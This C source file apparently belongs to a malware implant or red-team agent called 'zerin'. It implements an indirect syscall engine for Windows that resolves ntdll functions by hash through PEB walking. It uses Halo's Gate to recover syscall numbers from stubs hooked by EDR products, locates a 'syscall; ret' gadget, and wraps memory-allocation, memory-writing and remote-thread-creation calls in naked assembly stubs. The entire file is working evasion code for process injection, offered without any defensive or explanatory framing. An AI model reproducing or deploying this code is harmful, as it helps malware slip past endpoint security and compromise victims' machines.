#include "zerin.h"

#ifdef _WIN32

#include <winternl.h>
#include "indirect_syscalls.h"
#include "syscalls.h"

// ============================================================================
// Indirect Syscall Engine
//
// Flow:
//   1. Resolve each Nt* function address via PEB hash walking (existing code)
//   2. Extract the SSN from the function stub's bytes (mov eax, SSN)
//   3. Find a "syscall; ret" gadget inside ntdll's .text section
//   4. Naked assembly wrappers: mov r10,rcx; mov eax,SSN; jmp gadget
//
// Halo's Gate: if the stub is hooked (EDR overwrote the first bytes),
// scan neighbor stubs up/down to find an unhooked one and compute
// our SSN by offset (SSNs are sequential within ntdll).
// ============================================================================

// ---------------------------------------------------------------------------
// Global SSN table + gadget address
// Non-static so the naked asm stubs can reference them by symbol name.
// ---------------------------------------------------------------------------

DWORD sc_ssn_NtAllocateVirtualMemory    = 0;
DWORD sc_ssn_NtProtectVirtualMemory     = 0;
DWORD sc_ssn_NtWriteVirtualMemory       = 0;
DWORD sc_ssn_NtCreateThreadEx           = 0;
DWORD sc_ssn_NtClose                    = 0;
DWORD sc_ssn_NtQueryInformationProcess  = 0;
DWORD sc_ssn_NtFreeVirtualMemory        = 0;

// Address of a "syscall; ret" (0F 05 C3) gadget inside ntdll's .text section
void *sc_gadget_addr = NULL;

// Whether init succeeded
static int g_sc_ready = 0;

// HASH_NtFreeVirtualMemory is now provided by poly_hash.h via syscalls.h

// ---------------------------------------------------------------------------
// SSN extraction from ntdll stub
// ---------------------------------------------------------------------------

// Unhooked ntdll stub pattern (x64):
//   4C 8B D1          mov r10, rcx
//   B8 XX XX 00 00    mov eax, <SSN>
//   ...
//   0F 05             syscall
//   C3                ret
//
// If hooked, the first bytes (4C 8B D1 B8) will be overwritten with a JMP
// to the EDR's hook handler. We detect this and use Halo's Gate.

static int extract_ssn_direct(uint8_t *func_addr, DWORD *ssn) {
    // Check for standard unhooked stub: 4C 8B D1 B8 XX XX 00 00
    if (func_addr[0] == 0x4C &&
        func_addr[1] == 0x8B &&
        func_addr[2] == 0xD1 &&
        func_addr[3] == 0xB8) {
        *ssn = *(DWORD *)(func_addr + 4);
        return 0;
    }
    return -1; // Hooked or unrecognized pattern
}

// ---------------------------------------------------------------------------
// Halo's Gate — recover SSN from hooked stubs
//
// ntdll syscall stubs are laid out sequentially with incrementing SSNs.
// Each stub is typically 32 bytes (0x20). If our target stub is hooked,
// we search neighboring stubs (up and down) for an unhooked one, extract
// its SSN, and compute ours: target_SSN = neighbor_SSN ± offset.
// ---------------------------------------------------------------------------

#define STUB_SIZE 0x20  // Typical ntdll syscall stub size (32 bytes)
#define MAX_NEIGHBOR_SEARCH 32  // How far to search up/down

static int extract_ssn_halos_gate(uint8_t *func_addr, DWORD *ssn) {
    int i;

    // Search downward (higher SSNs)
    for (i = 1; i <= MAX_NEIGHBOR_SEARCH; i++) {
        uint8_t *neighbor = func_addr + (i * STUB_SIZE);
        DWORD neighbor_ssn;
        if (extract_ssn_direct(neighbor, &neighbor_ssn) == 0) {
            *ssn = neighbor_ssn - (DWORD)i;
            return 0;
        }
    }

    // Search upward (lower SSNs)
    for (i = 1; i <= MAX_NEIGHBOR_SEARCH; i++) {
        uint8_t *neighbor = func_addr - (i * STUB_SIZE);
        DWORD neighbor_ssn;
        if (extract_ssn_direct(neighbor, &neighbor_ssn) == 0) {
            *ssn = neighbor_ssn + (DWORD)i;
            return 0;
        }
    }

    return -1; // Could not recover SSN
}

// Combined extraction: try direct first, then Halo's Gate
static int extract_ssn(uint8_t *func_addr, DWORD *ssn) {
    if (extract_ssn_direct(func_addr, ssn) == 0)
        return 0;
    return extract_ssn_halos_gate(func_addr, ssn);
}

// ---------------------------------------------------------------------------
// Find a "syscall; ret" gadget in ntdll's .text section
// ---------------------------------------------------------------------------

static void *find_syscall_ret_gadget(void *ntdll_base) {
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)ntdll_base;
    IMAGE_NT_HEADERS *nt;
    IMAGE_SECTION_HEADER *sections;
    WORD i;

    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    nt = (IMAGE_NT_HEADERS *)((uint8_t *)ntdll_base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    sections = IMAGE_FIRST_SECTION(nt);

    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sections[i].Name, ".text", 5) == 0) {
            uint8_t *text = (uint8_t *)ntdll_base + sections[i].VirtualAddress;
            DWORD text_size = sections[i].Misc.VirtualSize;
            DWORD j;

            // Scan for the byte sequence: 0F 05 C3 (syscall; ret)
            for (j = 0; j + 2 < text_size; j++) {
                if (text[j]     == 0x0F &&
                    text[j + 1] == 0x05 &&
                    text[j + 2] == 0xC3) {
                    return &text[j];
                }
            }
        }
    }

    return NULL;
}

// ---------------------------------------------------------------------------
// Resolve a single syscall: PEB hash → address → SSN extraction
// ---------------------------------------------------------------------------

static int resolve_syscall(uint32_t func_hash, DWORD *out_ssn) {
    uint8_t *func_addr = (uint8_t *)resolve_api(HASH_NTDLL, func_hash);
    if (!func_addr) return -1;
    return extract_ssn(func_addr, out_ssn);
}

// ---------------------------------------------------------------------------
// Initialization — called once at agent startup
// ---------------------------------------------------------------------------

int indirect_syscalls_init(void) {
    void *ntdll_base;
    int failed = 0;

    // Get ntdll base address via PEB walking
    ntdll_base = get_module_by_hash(HASH_NTDLL);
    if (!ntdll_base) return -1;

    // Find the syscall;ret gadget
    sc_gadget_addr = find_syscall_ret_gadget(ntdll_base);
    if (!sc_gadget_addr) return -1;

    // Extract SSNs for each function
    if (resolve_syscall(HASH_NtAllocateVirtualMemory,   &sc_ssn_NtAllocateVirtualMemory)   != 0) failed++;
    if (resolve_syscall(HASH_NtProtectVirtualMemory,    &sc_ssn_NtProtectVirtualMemory)    != 0) failed++;
    if (resolve_syscall(HASH_NtWriteVirtualMemory,      &sc_ssn_NtWriteVirtualMemory)      != 0) failed++;
    if (resolve_syscall(HASH_NtCreateThreadEx,          &sc_ssn_NtCreateThreadEx)          != 0) failed++;
    if (resolve_syscall(HASH_NtClose,                   &sc_ssn_NtClose)                   != 0) failed++;
    if (resolve_syscall(HASH_NtQueryInformationProcess, &sc_ssn_NtQueryInformationProcess) != 0) failed++;
    if (resolve_syscall(HASH_NtFreeVirtualMemory,       &sc_ssn_NtFreeVirtualMemory)       != 0) failed++;

    g_sc_ready = (failed == 0) ? 1 : 0;
    return (failed == 0) ? 0 : -1;
}

int indirect_syscalls_ready(void) {
    return g_sc_ready;
}

// ============================================================================
// Naked assembly stubs
//
// Each stub has the EXACT same function signature as the real Nt* function.
// This is critical: the caller sets up the stack args (5th+ parameters)
// at the correct offsets, and our JMP to the syscall gadget preserves them.
//
// Pattern (3 instructions):
//   mov r10, rcx                           ; syscall convention: 1st arg in R10
//   mov eax, dword ptr [rip + sc_ssn_XXX]  ; load SSN from global
//   jmp qword ptr [rip + sc_gadget_addr]   ; indirect jump to ntdll's syscall;ret
//
// The "ret" inside the gadget pops our caller's return address — clean return.
// ============================================================================

// Suppress unused-parameter warnings for naked functions — parameters exist
// only to define the ABI calling convention, the body is pure assembly.
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wunused-parameter"

__attribute__((naked))
NTSTATUS sc_NtAllocateVirtualMemory(
    HANDLE ProcessHandle, PVOID *BaseAddress, ULONG_PTR ZeroBits,
    PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect) {
    __asm__ (
        ".intel_syntax noprefix\n\t"
        "mov r10, rcx\n\t"
        "mov eax, dword ptr [rip + sc_ssn_NtAllocateVirtualMemory]\n\t"
        "jmp qword ptr [rip + sc_gadget_addr]\n\t"
        ".att_syntax prefix\n\t"
    );
}

__attribute__((naked))
NTSTATUS sc_NtProtectVirtualMemory(
    HANDLE ProcessHandle, PVOID *BaseAddress, PSIZE_T RegionSize,
    ULONG NewProtect, PULONG OldProtect) {
    __asm__ (
        ".intel_syntax noprefix\n\t"
        "mov r10, rcx\n\t"
        "mov eax, dword ptr [rip + sc_ssn_NtProtectVirtualMemory]\n\t"
        "jmp qword ptr [rip + sc_gadget_addr]\n\t"
        ".att_syntax prefix\n\t"
    );
}

__attribute__((naked))
NTSTATUS sc_NtWriteVirtualMemory(
    HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
    SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten) {
    __asm__ (
        ".intel_syntax noprefix\n\t"
        "mov r10, rcx\n\t"
        "mov eax, dword ptr [rip + sc_ssn_NtWriteVirtualMemory]\n\t"
        "jmp qword ptr [rip + sc_gadget_addr]\n\t"
        ".att_syntax prefix\n\t"
    );
}

__attribute__((naked))
NTSTATUS sc_NtCreateThreadEx(
    PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess, PVOID ObjectAttributes,
    HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument,
    ULONG CreateFlags, SIZE_T ZeroBits, SIZE_T StackSize,
    SIZE_T MaximumStackSize, PVOID AttributeList) {
    __asm__ (
        ".intel_syntax noprefix\n\t"
        "mov r10, rcx\n\t"
        "mov eax, dword ptr [rip + sc_ssn_NtCreateThreadEx]\n\t"
        "jmp qword ptr [rip + sc_gadget_addr]\n\t"
        ".att_syntax prefix\n\t"
    );
}

__attribute__((naked))
NTSTATUS sc_NtClose(HANDLE Handle) {
    __asm__ (
        ".intel_syntax noprefix\n\t"
        "mov r10, rcx\n\t"
        "mov eax, dword ptr [rip + sc_ssn_NtClose]\n\t"
        "jmp qword ptr [rip + sc_gadget_addr]\n\t"
        ".att_syntax prefix\n\t"
    );
}

__attribute__((naked))
NTSTATUS sc_NtQueryInformationProcess(
    HANDLE ProcessHandle, ULONG ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength,
    PULONG ReturnLength) {
    __asm__ (
        ".intel_syntax noprefix\n\t"
        "mov r10, rcx\n\t"
        "mov eax, dword ptr [rip + sc_ssn_NtQueryInformationProcess]\n\t"
        "jmp qword ptr [rip + sc_gadget_addr]\n\t"
        ".att_syntax prefix\n\t"
    );
}

__attribute__((naked))
NTSTATUS sc_NtFreeVirtualMemory(
    HANDLE ProcessHandle, PVOID *BaseAddress,
    PSIZE_T RegionSize, ULONG FreeType) {
    __asm__ (
        ".intel_syntax noprefix\n\t"
        "mov r10, rcx\n\t"
        "mov eax, dword ptr [rip + sc_ssn_NtFreeVirtualMemory]\n\t"
        "jmp qword ptr [rip + sc_gadget_addr]\n\t"
        ".att_syntax prefix\n\t"
    );
}

#pragma GCC diagnostic pop

#endif // _WIN32
